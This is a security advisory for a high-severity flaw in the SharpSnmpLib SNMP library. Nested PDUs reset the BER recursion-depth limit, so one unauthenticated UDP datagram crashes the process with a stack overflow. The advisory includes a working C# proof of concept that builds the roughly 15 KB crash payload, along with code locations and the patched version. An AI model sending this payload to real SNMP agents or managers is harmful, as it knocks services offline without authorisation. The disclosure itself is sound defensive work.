---
title: Nested PDUs bypass the BER recursion-depth limit
summary: One UDP packet of about 15 KB crashes any app that reads SNMP messages with SharpSnmpLib, and whoever sends it doesn't need a password.
ghsa: GHSA-xwr3-gwm8-x7vv
repo: lextudio/sharpsnmplib
severity: high
cwes: [CWE-674]
ecosystem: nuget
packages:
  - { name: Lextm.SharpSnmpLib, affected: '<= 12.5.10', patched: 12.5.11 }
fixes:
  - https://github.com/lextudio/sharpsnmplib/commit/701fa6fd3c3315c282a8477bdc4c5f58c8ac141d
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: lextm, role: remediation_developer }
  - { login: lextm, role: coordinator }
timeline:
  - { date: 2026-11-25, event: reported }
  - { date: 2026-12-16, event: patched }
  - { date: 2026-12-16, event: released, note: 12.5.11 }
  - { date: 2026-12-16, event: published }
links:
  - { label: The earlier advisory on nested sequences, url: 'https://github.com/lextudio/sharpsnmplib/security/advisories/GHSA-c95m-cfxw-rjjq' }
---

## Summary

The BER decoder in #SNMP (Lextm.SharpSnmpLib) limits nesting depth with `DataFactory.MaxBerDepth` (32), but that limit is only applied to `SEQUENCE` decoding, not to PDU decoding, so it resets every time a PDU is entered. A single SNMP datagram whose body nests a PDU inside each PDU's varbind `SEQUENCE` drives the decoder's recursion past the limit until the .NET runtime aborts the process with an uncatchable stack overflow. The decode runs before any credential check, so an unauthenticated peer who can send one UDP datagram to an agent (or any application that passes received bytes to `MessageFactory.ParseMessages`) crashes it. This is the same class and impact as GHSA-c95m-cfxw-rjjq; the `MaxBerDepth` guard added in 12.5.8 fixes the pure-`SEQUENCE` variant but not this one.

## Details

`DataFactory.CreateSnmpData(int type, Stream stream, int depth)` forwards `depth` only to the `SEQUENCE` branch (`DataFactory.cs:91`); every PDU branch constructs the PDU with no depth argument (`DataFactory.cs:92`-`:101`). The PDU constructors take no `depth` parameter and decode their fields with the one-argument overload, which defaults `depth` back to `MaxBerDepth`: `GetRequestPdu` reads three `Integer32` fields and then its varbind section with `(Sequence)DataFactory.CreateSnmpData(stream)` (`GetRequestPdu.cs:67`-`:70`), and the other request, response and trap PDU constructors do the same. So the varbind `SEQUENCE` of every PDU starts a fresh depth budget of 32, and a structure of `SEQUENCE { ... PDU { varbind SEQUENCE { PDU { ... } } } }` recurses with no effective bound, limited only by input size and the runtime stack. `MessageFactory.ParseMessage` decodes the whole message with `DataFactory.CreateSnmpData(first, stream)` (`MessageFactory.cs:117`) before it reads the version or looks up the user/community, so the recursion and the crash happen before authentication.

## Proof of concept

Against the published 12.5.8 package, a message of roughly 15 KB (around 900 nested PDU/`SEQUENCE` pairs) aborts the process with `Stack overflow.` and exit code 134; the `SnmpException` catch never fires because a .NET stack overflow cannot be caught.

```csharp
static byte[] Tlv(byte tag, byte[] c) {
    var h = new List<byte> { tag };
    if (c.Length < 0x80) h.Add((byte)c.Length);
    else { var lb = new List<byte>(); var v = c.Length; while (v > 0) { lb.Insert(0,(byte)(v&0xff)); v>>=8; } h.Add((byte)(0x80|lb.Count)); h.AddRange(lb); }
    return h.Concat(c).ToArray();
}
byte[] i0 = { 0x02, 0x01, 0x00 };                 // INTEGER 0
byte[] node = { 0x30, 0x00 };                     // empty SEQUENCE
for (int i = 0; i < 900; i++)                      // nest a PDU per level
    node = Tlv(0xA0, i0.Concat(i0).Concat(i0).Concat(Tlv(0x30, node)).ToArray());
byte[] msg = Tlv(0x30, i0.Concat(Tlv(0x04, new byte[]{0x70,0x75,0x62})).Concat(node).ToArray());
MessageFactory.ParseMessages(msg, new UserRegistry());   // process aborts: stack overflow
```

## Impact

Any agent, manager or trap receiver built on this library hands each received datagram to `MessageFactory.ParseMessages` (or an equivalent decode), so one small unauthenticated datagram terminates the process. The guard that was added for GHSA-c95m-cfxw-rjjq blocks deeply nested `SEQUENCE` values but is reset at each PDU boundary, leaving the same denial of service reachable through nested PDUs on every current release.

## Patches

Fixed in 12.5.11. The decoder now counts the depth of `SEQUENCE`s and PDUs together, and throws an `SnmpException` past 64 levels.
